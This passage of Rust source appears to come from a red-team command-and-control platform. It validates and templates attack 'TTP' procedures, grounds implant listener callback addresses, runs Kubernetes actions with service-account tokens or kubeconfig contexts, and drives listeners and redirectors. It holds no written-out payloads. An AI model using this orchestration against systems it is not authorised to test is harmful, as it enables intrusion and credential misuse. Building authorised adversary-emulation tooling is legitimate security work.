use std::collections::HashMap;
use std::sync::atomic::{AtomicU64, Ordering};

use armory::{Armory, Procedure, ProcedureOperation, Ttp};
use c2::{ExecTtp, ExecutionOperation, OutputTransform, TtpExecuted, BUILTIN_C2_ID};
use ran_domain::{
    BinaryPresence, Entity, EntityId, K8sCluster, K8sCredential, K8sNode, K8sService, Listener,
    Merge, NameConfidence, Namespace, OperatorHost, Pod, ServiceAccount, UnknownSystem,
};
use serde::Deserialize;
use serde_json::Value as JsonValue;

use crate::analyzers::{default_rules, UNKNOWN_NAMESPACE};
use crate::effects::{ground_template, parse_effect_with_status};
use crate::external_parser::SystemFieldUpdates;
use crate::failure_analyzers::{
    classify_failure, detect_failure_signature, FAILURE_ANALYZER_EFFECT_ID,
};
use crate::grounding::{
    detect_ungrounded_vars, ground_args_from_context, ground_entity_parameters,
    ground_entity_ref_vars, resolve_argument_dependencies, resolve_template,
};
use crate::output_parsers::{
    build_no_parser_audit, build_parse_audit, parse_output_effect, ParsedEffect,
};
use crate::rules::run_rules_fixpoint;
use crate::shell_cmd::ground_binaries;
use crate::{FactsUpdate, ParseResult};

use crate::execution_record::ExecutionRecord;
use crate::traversal::{CommandTraversal, RouteWarning, TraversalHop};

use super::execution_planning::{
    ClientExecutionPlan, ClientExecutionPlanner, ProcedureExecutionSemantics,
};
use super::{
    Campaign, CampaignSystemEntityRef, ExecChannel, ExecuteActionError, ExecuteActionRequest,
    ExecuteActionResult, ExecutedActionEvent, TtpExecutionProcessing,
};

// ---------------------------------------------------------------------------
// Pipeline stage helpers (free functions)
// ---------------------------------------------------------------------------

fn validate_request(request: &ExecuteActionRequest) -> Result<(), ExecuteActionError> {
    if request.action_id.trim().is_empty() || request.target_id.trim().is_empty() {
        return Err(ExecuteActionError::InvalidInput(
            "actionId and targetId are required".to_string(),
        ));
    }
    if let Some(seconds) = request.execution_timeout_seconds {
        if !(1..=3600).contains(&seconds) {
            return Err(ExecuteActionError::InvalidInput(
                "executionTimeoutSeconds must be between 1 and 3600".to_string(),
            ));
        }
    }
    Ok(())
}

fn redact_url_credentials(args: &mut HashMap<String, String>) {
    for value in args.values_mut() {
        let Ok(mut url) = url::Url::parse(value) else {
            continue;
        };
        if !url.username().is_empty() || url.password().is_some() {
            let _ = url.set_username("redacted");
            let _ = url.set_password(None);
            *value = url.to_string();
        }
    }
}

fn resolve_ttp_and_defaults(
    action_id: &str,
    mut args: HashMap<String, String>,
    armory: &Armory,
) -> Result<(Ttp, HashMap<String, String>), ExecuteActionError> {
    let ttp = armory.get_ttp(action_id).cloned().ok_or_else(|| {
        ExecuteActionError::NotFound(format!("No TTP with ID '{}' found", action_id))
    })?;
    if ttp.status.eq_ignore_ascii_case("disabled") {
        return Err(ExecuteActionError::InvalidInput(format!(
            "TTP with ID '{}' is disabled",
            action_id
        )));
    }
    for p in &ttp.params {
        if !args.contains_key(&p.name) && !p.default.is_empty() {
            args.insert(p.name.clone(), p.default.clone());
        }
    }
    Ok((ttp, args))
}

/// Validate and normalize list-valued action parameters before template
/// rendering. The execution transport carries strings, so lists are encoded as
/// JSON precisely once at this boundary rather than interpolated as quoted
/// JSON into a Kubernetes manifest.
fn normalize_string_list_params(
    ttp: &Ttp,
    args: &mut HashMap<String, String>,
) -> Result<(), ExecuteActionError> {
    for param in &ttp.params {
        if param.param_type != "stringList" {
            continue;
        }
        let Some(value) = args.get(&param.name) else {
            continue;
        };
        let values = serde_json::from_str::<Vec<String>>(value).map_err(|_| {
            ExecuteActionError::InvalidInput(format!(
                "parameter '{}' must be a list of strings",
                param.name
            ))
        })?;
        let encoded = serde_json::to_string(&values).expect("strings always serialize to JSON");
        args.insert(param.name.clone(), encoded);
    }
    Ok(())
}

fn validate_option_params(
    ttp: &Ttp,
    args: &HashMap<String, String>,
) -> Result<(), ExecuteActionError> {
    for param in &ttp.params {
        if param.options.is_empty() {
            continue;
        }
        let Some(value) = args.get(&param.name) else {
            continue;
        };
        let invalid_value = if param.param_type == "stringList" {
            match serde_json::from_str::<Vec<String>>(value) {
                Ok(values) => values
                    .into_iter()
                    .find(|item| !param.options.contains(item)),
                Err(_) => Some(value.clone()),
            }
        } else if param.options.contains(value) {
            None
        } else {
            Some(value.clone())
        };
        if invalid_value.is_some() {
            return Err(ExecuteActionError::InvalidInput(format!(
                "parameter '{}' must be one of: {}",
                param.name,
                param.options.join(", ")
            )));
        }
    }
    Ok(())
}

fn validate_typed_path_params(
    ttp: &Ttp,
    args: &HashMap<String, String>,
) -> Result<(), ExecuteActionError> {
    for param in &ttp.params {
        let value = args
            .get(&param.name)
            .map(String::as_str)
            .unwrap_or("")
            .trim();
        if param.param_type.eq_ignore_ascii_case("FileSource") {
            if value.is_empty() {
                return Err(ExecuteActionError::InvalidInput(format!(
                    "parameter '{}' must not be empty",
                    param.name
                )));
            }
            if value.chars().any(char::is_control) {
                return Err(ExecuteActionError::InvalidInput(format!(
                    "parameter '{}' must not contain control characters",
                    param.name
                )));
            }

            let lower = value.to_ascii_lowercase();
            if lower.starts_with("http:") || lower.starts_with("https:") {
                let url = url::Url::parse(value).map_err(|_| {
                    ExecuteActionError::InvalidInput(format!(
                        "parameter '{}' must be a valid HTTP(S) URL or local filesystem path",
                        param.name
                    ))
                })?;
                if !matches!(url.scheme(), "http" | "https") || url.host_str().is_none() {
                    return Err(ExecuteActionError::InvalidInput(format!(
                        "parameter '{}' URL must use HTTP or HTTPS and include a host",
                        param.name
                    )));
                }
                if !url.username().is_empty() || url.password().is_some() {
                    return Err(ExecuteActionError::InvalidInput(format!(
                        "parameter '{}' URL must not contain embedded credentials",
                        param.name
                    )));
                }
            } else if value.contains(':') {
                return Err(ExecuteActionError::InvalidInput(format!(
                    "parameter '{}' must be a local filesystem path or an HTTP(S) URL",
                    param.name
                )));
            }
        } else if param.param_type.eq_ignore_ascii_case("AbsolutePath") {
            if value.is_empty() {
                return Err(ExecuteActionError::InvalidInput(format!(
                    "parameter '{}' must not be empty",
                    param.name
                )));
            }
            if !value.starts_with('/') {
                return Err(ExecuteActionError::InvalidInput(format!(
                    "parameter '{}' must be an absolute path",
                    param.name
                )));
            }
            if value.contains(':') || value.chars().any(char::is_control) {
                return Err(ExecuteActionError::InvalidInput(format!(
                    "parameter '{}' is not a valid absolute path",
                    param.name
                )));
            }
            if value
                .split('/')
                .any(|component| component == "." || component == "..")
            {
                return Err(ExecuteActionError::InvalidInput(format!(
                    "parameter '{}' must not contain '.' or '..' path segments",
                    param.name
                )));
            }
        }
    }
    Ok(())
}

fn validate_grounded_entity_params(
    ttp: &Ttp,
    args: &HashMap<String, String>,
) -> Result<(), ExecuteActionError> {
    for param in &ttp.params {
        if !ttp_references_param(ttp, &param.name) {
            continue;
        }
        let Some(value) = args.get(&param.name).map(|value| value.trim()) else {
            continue;
        };
        let valid = if param.param_type.eq_ignore_ascii_case("Pod") {
            is_dns_subdomain(value)
        } else if param.param_type.eq_ignore_ascii_case("Namespace") {
            is_dns_label(value)
        } else {
            continue;
        };
        if !valid {
            return Err(ExecuteActionError::InvalidInput(format!(
                "parameter '{}' is not a valid Kubernetes {} name",
                param.name, param.param_type
            )));
        }
    }
    Ok(())
}

/// Ground listener callback defaults from an explicitly selected Listener entity.
///
/// `${LISTENER}` means the single observed address of the OperatorHost that
/// contains the C2 hosting the selected listener. It deliberately never means
/// the listener entity ID. A listener only records its transport and port, and
/// selecting one of several host addresses would be a guess about the target's
/// return path, so ambiguous or missing address knowledge is rejected.
pub(crate) fn ground_listener_defaults(
    ttp: &Ttp,
    args: &mut HashMap<String, String>,
    campaign: &Campaign,
) -> Result<(), ExecuteActionError> {
    let host_placeholder = "${LISTENER}";
    let port_placeholder = "${LISTENER_PORT}";
    let host_default_referenced = listener_default_references(ttp, args, host_placeholder);
    let port_default_referenced = listener_default_references(ttp, args, port_placeholder);
    let host_needed = (ttp_references(ttp, host_placeholder)
        && listener_value_needs_default(args, "LISTENER", host_placeholder))
        || (host_default_referenced
            && listener_value_needs_default(args, "LISTENER", host_placeholder));
    let port_needed = (ttp_references(ttp, port_placeholder)
        && listener_value_needs_default(args, "LISTENER_PORT", port_placeholder))
        || (port_default_referenced
            && listener_value_needs_default(args, "LISTENER_PORT", port_placeholder));

    if !host_needed && !port_needed && !host_default_referenced && !port_default_referenced {
        return Ok(());
    }

    if !host_needed && !port_needed {
        return ground_listener_tokens_in_declared_defaults(ttp, args);
    }

    let listener_params: Vec<_> = ttp
        .params
        .iter()
        .filter(|param| param.param_type.eq_ignore_ascii_case("Listener"))
        .collect();
    if listener_params.len() != 1 {
        return Err(ExecuteActionError::InvalidInput(format!(
            "action '{}' uses ${{LISTENER}} or ${{LISTENER_PORT}} defaults and must declare exactly one Listener parameter",
            ttp.id
        )));
    }
    let selection_name = &listener_params[0].name;
    let selected_id = args
        .get(selection_name)
        .map(String::as_str)
        .map(str::trim)
        .filter(|value| !value.is_empty() && !value.starts_with("${"))
        .ok_or_else(|| {
            ExecuteActionError::InvalidInput(format!(
                "action '{}' needs a Listener selection in parameter '{}' to ground ${{LISTENER}} and ${{LISTENER_PORT}}",
                ttp.id, selection_name
            ))
        })?;
    let listener_id = EntityId::new(selected_id);
    let listener = campaign
        .entities
        .find::<Listener>(&listener_id)
        .ok_or_else(|| {
            ExecuteActionError::InvalidInput(format!(
                "Listener parameter '{}' must select an active Listener entity, got '{}'",
                selection_name, selected_id
            ))
        })?;

    let c2_ids = campaign.graph.sources_of(&listener_id, "hosts-listener");
    if c2_ids.len() != 1 {
        return Err(ExecuteActionError::InvalidInput(format!(
            "selected Listener '{}' is not hosted by exactly one active C2",
            selected_id
        )));
    }
    let listener_host = if host_needed {
        let operator_hosts: Vec<_> = campaign
            .graph
            .sources_of(c2_ids[0], "contains")
            .into_iter()
            .filter(|id| campaign.entities.find::<OperatorHost>(id).is_some())
            .collect();
        if operator_hosts.len() != 1 {
            return Err(ExecuteActionError::InvalidInput(format!(
                "cannot determine the operator host for selected Listener '{}'",
                selected_id
            )));
        }
        let host = campaign
            .entities
            .find::<OperatorHost>(operator_hosts[0])
            .expect("operator host was checked above");
        let mut addresses: Vec<String> = host.system.ips.iter().map(ToString::to_string).collect();
        addresses.sort();
        addresses.dedup();
        match addresses.as_slice() {
            [address] => Some(address.clone()),
            [] => {
                return Err(ExecuteActionError::InvalidInput(format!(
                    "cannot ground ${{LISTENER}} for selected Listener '{}': its C2 host has no reachable address recorded",
                    selected_id
                )));
            }
            _ => {
                return Err(ExecuteActionError::InvalidInput(format!(
                    "cannot ground ${{LISTENER}} for selected Listener '{}': its C2 host has multiple reachable addresses; provide an explicit LISTENER value",
                    selected_id
                )));
            }
        }
    } else {
        None
    };

    for (key, value) in args.iter_mut() {
        if host_needed
            && (value.trim() == host_placeholder
                || (key.eq_ignore_ascii_case("LISTENER") && value.trim().is_empty()))
        {
            *value = listener_host.clone().expect("host is resolved when needed");
        } else if port_needed
            && (value.trim() == port_placeholder
                || (key.eq_ignore_ascii_case("LISTENER_PORT") && value.trim().is_empty()))
        {
            *value = listener.port.to_string();
        }
    }
    if host_needed {
        args.insert(
            "LISTENER".to_string(),
            listener_host.expect("host is resolved when needed"),
        );
    }
    if port_needed {
        args.entry("LISTENER_PORT".to_string())
            .or_insert_with(|| listener.port.to_string());
    }
    ground_listener_tokens_in_declared_defaults(ttp, args)
}

fn ground_listener_tokens_in_declared_defaults(
    ttp: &Ttp,
    args: &mut HashMap<String, String>,
) -> Result<(), ExecuteActionError> {
    for param in &ttp.params {
        let is_declared_default = args
            .get(&param.name)
            .is_some_and(|value| value_matches_declared_default(param, value));
        if is_declared_default && param.default.contains("${LISTENER") {
            let value = args
                .get(&param.name)
                .expect("declared default was checked above")
                .clone();
            let grounded = ground_template(&value, args);
            if grounded.contains("${LISTENER}") || grounded.contains("${LISTENER_PORT}") {
                return Err(ExecuteActionError::InvalidInput(format!(
                    "action '{}' has unresolved listener defaults in parameter '{}'; select a Listener or provide concrete LISTENER and LISTENER_PORT values",
                    ttp.id, param.name
                )));
            }
            args.insert(param.name.clone(), grounded);
        }
    }
    Ok(())
}

fn listener_default_references(
    ttp: &Ttp,
    args: &HashMap<String, String>,
    placeholder: &str,
) -> bool {
    ttp.params.iter().any(|param| {
        param.default.contains(placeholder)
            && args
                .get(&param.name)
                .is_some_and(|value| value_matches_declared_default(param, value))
            && ttp_references_param(ttp, &param.name)
    })
}

/// A parameter can be interpolated either as `${NAME}` or as a Tera variable,
/// including a filtered expression such as `{{ Arguments | json_encode }}`.
fn ttp_references_param(ttp: &Ttp, name: &str) -> bool {
    let dollar_placeholder = format!("${{{}}}", name);
    let tera_with_space = format!("{{{{ {}", name);
    let tera_without_space = format!("{{{{{}", name);
    ttp.procedures.iter().any(|procedure| {
        procedure.command.contains(&dollar_placeholder)
            || procedure.command.contains(&tera_with_space)
            || procedure.command.contains(&tera_without_space)
    }) || ttp
        .effects
        .iter()
        .any(|effect| effect.contains(&dollar_placeholder))
}

fn value_matches_declared_default(param: &armory::TtpParam, value: &str) -> bool {
    if param.param_type != "stringList" {
        return value == param.default;
    }
    matches!(
        (
            serde_json::from_str::<Vec<String>>(value),
            serde_json::from_str::<Vec<String>>(&param.default),
        ),
        (Ok(value), Ok(default)) if value == default
    )
}

fn listener_value_needs_default(
    args: &HashMap<String, String>,
    key: &str,
    placeholder: &str,
) -> bool {
    args.get(key)
        .is_none_or(|value| value.trim().is_empty() || value.trim() == placeholder)
}

fn ttp_references(ttp: &Ttp, placeholder: &str) -> bool {
    ttp.procedures
        .iter()
        .any(|procedure| procedure.command.contains(placeholder))
        || ttp
            .effects
            .iter()
            .any(|effect| effect.contains(placeholder))
}

/// Normalise the caller-supplied `exec_system_id` hint.
///
/// Treats missing, whitespace-only, or "same as target" values as unspecified
/// so that channel resolution can apply its own logic without special-casing
/// the common UI default of echoing the target ID back.
fn normalise_exec_hint(exec_system_id: Option<&str>, target_id: &str) -> Option<String> {
    exec_system_id
        .map(str::trim)
        .filter(|s| !s.is_empty() && *s != target_id)
        .map(str::to_string)
}

#[derive(Debug, Clone)]
enum ResolvedK8sAuth {
    ServiceAccount {
        id: String,
        token: String,
    },
    Kubeconfig {
        id: String,
        /// The kubeconfig context this credential selects. Emitted as
        /// `--context` so kubectl targets the chosen identity rather than the
        /// file's current-context.
        context: Option<String>,
    },
}

impl ResolvedK8sAuth {
    fn id(&self) -> &str {
        match self {
            Self::ServiceAccount { id, .. } | Self::Kubeconfig { id, .. } => id,
        }
    }

    fn kubectl_arg(&self, use_local_client: bool) -> String {
        match self {
            Self::ServiceAccount { .. } if use_local_client => {
                "--kubeconfig \"$KUBECONFIG\"".to_string()
            }
            Self::ServiceAccount { token, .. } => {
                format!("--token {}", shell_words::quote(token))
            }
            Self::Kubeconfig { context, .. } => {
                let mut arg = "--kubeconfig \"$KUBECONFIG\"".to_string();
                if let Some(context) = context.as_deref().filter(|c| !c.trim().is_empty()) {
                    arg.push_str(&format!(" --context {}", shell_words::quote(context)));
                }
                arg
            }
        }
    }

    fn token(&self) -> Option<&str> {
        match self {
            Self::ServiceAccount { token, .. } => Some(token),
            Self::Kubeconfig { .. } => None,
        }
    }

    fn uses_kubeconfig(&self) -> bool {
        matches!(self, Self::Kubeconfig { .. })
    }
}

/// Typed C2-side operations that should never require a graph execution route.
fn is_local_control_operation(operation: &ProcedureOperation) -> bool {
    match operation {
        ProcedureOperation::Shell => false,
        ProcedureOperation::StartRanplantSession { .. } => false,
        ProcedureOperation::KubernetesExecSession { interactive, .. } => {
            interactive.trim().eq_ignore_ascii_case("true")
        }
        ProcedureOperation::SelfSubjectRulesReview { .. }
        | ProcedureOperation::StartListener { .. }
        | ProcedureOperation::StopListener { .. }
        | ProcedureOperation::KillSession { .. }
        | ProcedureOperation::StartRedirector { .. }
        | ProcedureOperation::StopRedirector { .. }
        | ProcedureOperation::Noop => true,
    }
}

fn ground_procedure_operation(operation: &mut ProcedureOperation, args: &HashMap<String, String>) {
    let ground = |value: &mut String| *value = ground_template(value, args);
    match operation {
        ProcedureOperation::Shell | ProcedureOperation::Noop => {}
        ProcedureOperation::SelfSubjectRulesReview { namespace } => ground(namespace),
        ProcedureOperation::KubernetesExecSession {
            interactive,
            container,
        } => {
            ground(interactive);
            ground(container);
        }
        ProcedureOperation::StartListener { port, protocol } => {
            ground(port);
            ground(protocol);
        }
        ProcedureOperation::StopListener { listener } => ground(listener),
        ProcedureOperation::KillSession { session } => ground(session),
        ProcedureOperation::StartRanplantSession { listener_port } => ground(listener_port),
        ProcedureOperation::StartRedirector {
            play_id,
            remote_port,
            listener,
        } => {
            ground(play_id);
            ground(remote_port);
            ground(listener);
        }
        ProcedureOperation::StopRedirector { redirector } => ground(redirector),
    }
}

/// Ground the procedure command and all TTP effects with the collected args.
///
/// Emits a structured warning for every variable that remains unresolved after
/// all passes (except `${CMD}`, which is intentionally preserved as the
/// hop-injection slot).
///
fn ground_procedure_and_effects(
    procedure: &mut Procedure,
    effects: &mut [String],
    args: &mut HashMap<String, String>,
    ttp_id: &str,
) {
    procedure.command = ground_template(&procedure.command, args);
    if let Some(http_req) = procedure.http_request.as_mut() {
        ground_json_value(http_req, args);
    }
    if let Some(k8s_req) = procedure.k8s_request.as_mut() {
        ground_json_value(k8s_req, args);
    }
    if let Some(steps) = procedure.steps.as_mut() {
        ground_json_value(steps, args);
    }
    ground_procedure_operation(&mut procedure.operation, args);
    for effect in effects.iter_mut() {
        *effect = ground_template(effect, args);
    }

    for var in detect_ungrounded_vars(&procedure.command)
        .into_iter()
        .filter(|v| v != "CMD")
    {
        tracing::warn!(
            ttp_id,
            var,
            "ungrounded variable in procedure command - \
             check TTP params or target entity context"
        );
    }
}

/// Materialize the reusable command template stored on execution-channel
/// effects. Unlike the command that runs now, this keeps an inner-command slot
/// for later traversals. Structured HTTP bodies use a JSON-aware slot so the
/// eventual command is encoded before it is inserted into the request body.
fn materialize_procedure_envelope(
    procedure: &Procedure,
    args: &HashMap<String, String>,
    armory: &Armory,
    auth_token: Option<&str>,
    use_kubeconfig: bool,
) -> Result<String, ExecuteActionError> {
    let mut envelope_procedure = procedure.clone();
    let mut envelope_args = args.clone();
    if envelope_procedure.http_request.is_some() {
        envelope_args.insert("CMD".to_string(), "${CMD_JSON}".to_string());
    } else {
        envelope_args.retain(|key, _| !key.eq_ignore_ascii_case("CMD"));
    }

    envelope_procedure.command = ground_template(&envelope_procedure.command, &envelope_args);
    if let Some(http_req) = envelope_procedure.http_request.as_mut() {
        ground_json_value(http_req, &envelope_args);
    }
    if let Some(k8s_req) = envelope_procedure.k8s_request.as_mut() {
        ground_json_value(k8s_req, &envelope_args);
    }
    if let Some(steps) = envelope_procedure.steps.as_mut() {
        ground_json_value(steps, &envelope_args);
    }
    ground_procedure_operation(&mut envelope_procedure.operation, &envelope_args);

    if use_kubeconfig {
        if envelope_procedure.command.trim().is_empty() {
            if let Some(request) = envelope_procedure.k8s_request.clone() {
                envelope_procedure.command = describe_k8s_request(&envelope_procedure.id, request)?;
            } else if let Some(request) = envelope_procedure.http_request.clone() {
                envelope_procedure.command =
                    describe_authenticated_http_request(&envelope_procedure.id, request)?;
            }
        }
    } else {
        materialize_k8s_request(&mut envelope_procedure, armory, auth_token)?;
    }
    materialize_steps(&mut envelope_procedure, armory)?;
    if !use_kubeconfig {
        materialize_abstract_http_request(&mut envelope_procedure, armory, auth_token)?;
    }

    Ok(envelope_procedure.command)
}

fn parse_operation_port(value: &str, field: &str) -> Result<u16, ExecuteActionError> {
    value
        .trim()
        .parse::<u16>()
        .ok()
        .filter(|port| *port > 0)
        .ok_or_else(|| {
            ExecuteActionError::InvalidInput(format!(
                "procedure operation field '{field}' must be a port between 1 and 65535"
            ))
        })
}

fn required_operation_value(value: &str, field: &str) -> Result<String, ExecuteActionError> {
    let value = value.trim();
    if value.is_empty() {
        Err(ExecuteActionError::InvalidInput(format!(
            "procedure operation field '{field}' must not be empty"
        )))
    } else {
        Ok(value.to_string())
    }
}

fn materialize_shell_operation(
    procedure: &Procedure,
    use_kubeconfig: bool,
) -> Result<ExecutionOperation, ExecuteActionError> {
    if use_kubeconfig {
        if let Some(request) = procedure.k8s_request.clone() {
            return Ok(ExecutionOperation::KubernetesRequest { request });
        }
        if let Some(request) = procedure.http_request.clone() {
            return Ok(ExecutionOperation::AuthenticatedHttpRequest { request });
        }
        if crate::ttp_applicability::procedure_uses_k8s_auth(procedure) {
            return Ok(ExecutionOperation::KubernetesCommand {
                command: procedure.command.clone(),
            });
        }
    }

    if procedure.is_local_command == Some(true) {
        Ok(ExecutionOperation::LocalShell {
            command: procedure.command.clone(),
        })
    } else {
        Ok(ExecutionOperation::Shell {
            command: procedure.command.clone(),
        })
    }
}

fn is_dns_label(value: &str) -> bool {
    value.len() <= 63 && is_dns_name(value, false)
}

fn is_dns_subdomain(value: &str) -> bool {
    value.len() <= 253 && is_dns_name(value, true)
}

fn is_dns_name(value: &str, allow_dot: bool) -> bool {
    !value.is_empty()
        && value.split('.').all(|label| {
            !label.is_empty()
                && (allow_dot || value == label)
                && label.len() <= 63
                && label
                    .bytes()
                    .all(|byte| byte.is_ascii_lowercase() || byte.is_ascii_digit() || byte == b'-')
                && label
                    .as_bytes()
                    .first()
                    .is_some_and(u8::is_ascii_alphanumeric)
                && label
                    .as_bytes()
                    .last()
                    .is_some_and(u8::is_ascii_alphanumeric)
        })
}

fn materialize_execution_operation(
    procedure: &Procedure,
    use_kubeconfig: bool,
) -> Result<ExecutionOperation, ExecuteActionError> {
    match &procedure.operation {
        ProcedureOperation::Shell => materialize_shell_operation(procedure, use_kubeconfig),
        ProcedureOperation::SelfSubjectRulesReview { namespace } => {
            Ok(ExecutionOperation::SelfSubjectRulesReview {
                namespace: required_operation_value(namespace, "namespace")?,
            })
        }
        ProcedureOperation::KubernetesExecSession {
            interactive,
            container,
        } => {
            if interactive.trim().eq_ignore_ascii_case("true") {
                let container = container.trim();
                Ok(ExecutionOperation::KubernetesExecSession {
                    container: (!container.is_empty()).then(|| container.to_string()),
                })
            } else {
                materialize_shell_operation(procedure, use_kubeconfig)
            }
        }
        ProcedureOperation::StartListener { port, protocol } => {
            Ok(ExecutionOperation::StartListener {
                port: parse_operation_port(port, "port")?,
                protocol: required_operation_value(protocol, "protocol")?,
            })
        }
        ProcedureOperation::StopListener { listener } => Ok(ExecutionOperation::StopListener {
            listener: required_operation_value(listener, "listener")?,
        }),
        ProcedureOperation::KillSession { session } => Ok(ExecutionOperation::KillSession {
            session: required_operation_value(session, "session")?,
        }),
        ProcedureOperation::StartRanplantSession { listener_port } => {
            Ok(ExecutionOperation::StartRanplantSession {
                command: required_operation_value(&procedure.command, "command")?,
                listener_port: parse_operation_port(listener_port, "listener_port")?,
            })
        }
        ProcedureOperation::StartRedirector {
            play_id,
            remote_port,
            listener,
        } => Ok(ExecutionOperation::StartRedirector {
            play_id: required_operation_value(play_id, "play_id")?,
            remote_port: parse_operation_port(remote_port, "remote_port")?,
            listener: required_operation_value(listener, "listener")?,
        }),
        ProcedureOperation::StopRedirector { redirector } => {
            Ok(ExecutionOperation::StopRedirector {
                redirector: required_operation_value(redirector, "redirector")?,
            })
        }
        ProcedureOperation::Noop => Ok(ExecutionOperation::Noop),
    }
}

#[derive(Debug, Deserialize)]
#[serde(untagged)]
enum BoolOrString {
    Bool(bool),
    Str(String),
}

impl BoolOrString {
    fn is_true(&self) -> bool {
        match self {
            BoolOrString::Bool(b) => *b,
            BoolOrString::Str(s) => s.trim().eq_ignore_ascii_case("true"),
        }
    }
}

impl Default for BoolOrString {
    fn default() -> Self {
        BoolOrString::Bool(true)
    }
}

#[derive(Debug, Deserialize)]
struct HttpRequestSpec {
    /// Explicitly marks an HTTP request whose bearer credentials come from
    /// the action's Authenticate As identity.
    #[serde(default)]
    authentication: String,
    url: String,
    #[serde(default = "default_http_method")]
    method: String,
    #[serde(default)]
    headers: HashMap<String, String>,
    #[serde(default)]
    body: String,
    #[serde(default = "default_timeout_seconds")]
    timeout_seconds: u64,
    #[serde(default)]
    use_ca: BoolOrString,
    #[serde(default)]
    ca_path: String,
    /// Save response body to this path; empty string means stdout.
    /// The alias `to` matches the `steps: [{fetch:}]` field name.
    #[serde(default, alias = "to")]
    output: String,
    #[serde(default)]
    follow_redirects: bool,
    /// When set, the response must be a JSON object containing this string
    /// field. Its value becomes command stdout before failure/effect parsing.
    #[serde(default)]
    response_output_field: String,
}

pub(super) fn http_response_output_transform(procedure: &Procedure) -> Option<OutputTransform> {
    let request = procedure.http_request.as_ref()?.clone();
    let spec: HttpRequestSpec = serde_json::from_value(request).ok()?;
    let field = spec.response_output_field.trim();
    if field.is_empty() {
        None
    } else {
        Some(OutputTransform::JsonField {
            field: field.to_string(),
        })
    }
}

#[derive(Debug, Deserialize)]
struct KubernetesRequestSpec {
    authentication: String,
    api_server: String,
    api: String,
    resource: String,
    #[serde(default)]
    namespace: String,
    #[serde(default = "default_cluster_scoped")]
    cluster_scoped: BoolOrString,
    #[serde(default)]
    query: String,
    #[serde(default = "default_http_method")]
    method: String,
    #[serde(default)]
    use_ca: BoolOrString,
    #[serde(default)]
    ca_path: String,
    #[serde(default = "default_timeout_seconds")]
    timeout_seconds: u64,
}

fn validate_k8s_request_auth(
    procedure_id: &str,
    spec: &KubernetesRequestSpec,
) -> Result<(), ExecuteActionError> {
    if spec.authentication.trim().is_empty() {
        return Err(ExecuteActionError::InvalidInput(format!(
            "k8s_request procedure '{}' must declare authentication: ${{K8S_AUTH}}",
            procedure_id
        )));
    }
    Ok(())
}

fn build_k8s_resource_path(spec: &KubernetesRequestSpec) -> String {
    let api = spec.api.trim_matches('/');
    let resource = spec.resource.trim_matches('/');

    let base = format!("/{}", api);

    let resource_path = if spec.cluster_scoped.is_true() || spec.namespace.trim().is_empty() {
        format!("{}/{}", base, resource)
    } else {
        format!("{}/namespaces/{}/{}", base, spec.namespace.trim(), resource)
    };

    if spec.query.trim().is_empty() {
        resource_path
    } else {
        format!("{}?{}", resource_path, spec.query.trim())
    }
}

fn build_k8s_url(spec: &KubernetesRequestSpec) -> String {
    format!(
        "{}{}",
        spec.api_server.trim_end_matches('/'),
        build_k8s_resource_path(spec)
    )
}

/// Build a secret-free request line for native Kubernetes client executions.
/// Structured requests do not have a shell command, but the execution record
/// and flow drawer still need to show what was sent to the API server.
fn describe_k8s_request(
    procedure_id: &str,
    request: JsonValue,
) -> Result<String, ExecuteActionError> {
    let spec: KubernetesRequestSpec = serde_json::from_value(request).map_err(|e| {
        ExecuteActionError::InvalidInput(format!(
            "invalid k8s_request in procedure '{}': {}",
            procedure_id, e
        ))
    })?;
    validate_k8s_request_auth(procedure_id, &spec)?;
    let method = if spec.method.trim().is_empty() {
        "GET"
    } else {
        spec.method.trim()
    };
    Ok(format!(
        "{} {}",
        method.to_ascii_uppercase(),
        build_k8s_resource_path(&spec)
    ))
}

fn describe_authenticated_http_request(
    procedure_id: &str,
    request: JsonValue,
) -> Result<String, ExecuteActionError> {
    let spec: HttpRequestSpec = serde_json::from_value(request).map_err(|e| {
        ExecuteActionError::InvalidInput(format!(
            "invalid http_request in procedure '{}': {}",
            procedure_id, e
        ))
    })?;
    if spec.authentication.trim().is_empty() {
        return Err(ExecuteActionError::InvalidInput(format!(
            "Kubernetes http_request procedure '{}' must declare authentication: ${{K8S_AUTH}}",
            procedure_id
        )));
    }
    let method = if spec.method.trim().is_empty() {
        "GET"
    } else {
        spec.method.trim()
    };
    Ok(format!(
        "{} {}",
        method.to_ascii_uppercase(),
        spec.url.trim()
    ))
}

#[derive(Debug, Deserialize)]
#[serde(untagged)]
enum StepSpec {
    Fetch { fetch: Box<HttpRequestSpec> },
    Chmod { chmod: String },
    Run { run: String },
}

/// Recursively apply template grounding to all string values inside a JSON value.
pub(super) fn ground_json_value(val: &mut JsonValue, args: &HashMap<String, String>) {
    match val {
        JsonValue::String(s) => {
            *s = ground_template(&resolve_template(s, args), args);
        }
        JsonValue::Object(map) => {
            for v in map.values_mut() {
                ground_json_value(v, args);
            }
        }
        JsonValue::Array(arr) => {
            for v in arr.iter_mut() {
                ground_json_value(v, args);
            }
        }
        _ => {}
    }
}

fn default_http_method() -> String {
    "GET".to_string()
}

fn default_timeout_seconds() -> u64 {
    30
}

fn default_cluster_scoped() -> BoolOrString {
    BoolOrString::Bool(false)
}

/// Render an HTTP request command using the tool TTP identified by `tool_id`.
///
/// Maps `spec` fields to the tool TTP's parameter names, renders the Tera
/// template from the tool's first procedure, and returns the fully grounded
/// shell command.  Returns `None` when the tool is not found in the armory.
fn render_http_via_tool(spec: &HttpRequestSpec, tool_id: &str, armory: &Armory) -> Option<String> {
    let tool_ttp = armory.get_tool_ttp(tool_id)?;
    let tool_proc = tool_ttp.procedures.first()?;

    let headers_json = serde_json::to_string(&spec.headers).unwrap_or_else(|_| "{}".to_string());

    let mut args: HashMap<String, String> = HashMap::new();
    args.insert("URL".to_string(), spec.url.clone());
    args.insert(
        "METHOD".to_string(),
        if spec.method.trim().is_empty() {
            "GET".to_string()
        } else {
            spec.method.trim().to_string()
        },
    );
    args.insert("HEADERS".to_string(), headers_json);
    args.insert("PAYLOAD".to_string(), spec.body.clone());
    args.insert(
        "TIMEOUT".to_string(),
        spec.timeout_seconds.max(1).to_string(),
    );
    args.insert("USE_CA".to_string(), spec.use_ca.is_true().to_string());
    args.insert("CA_PATH".to_string(), spec.ca_path.clone());
    args.insert("OUTPUT".to_string(), spec.output.clone());
    args.insert(
        "FOLLOW_REDIRECTS".to_string(),
        spec.follow_redirects.to_string(),
    );

    let rendered = resolve_template(&tool_proc.command, &args);
    Some(ground_template(&rendered, &args))
}

fn materialize_steps(procedure: &mut Procedure, armory: &Armory) -> Result<(), ExecuteActionError> {
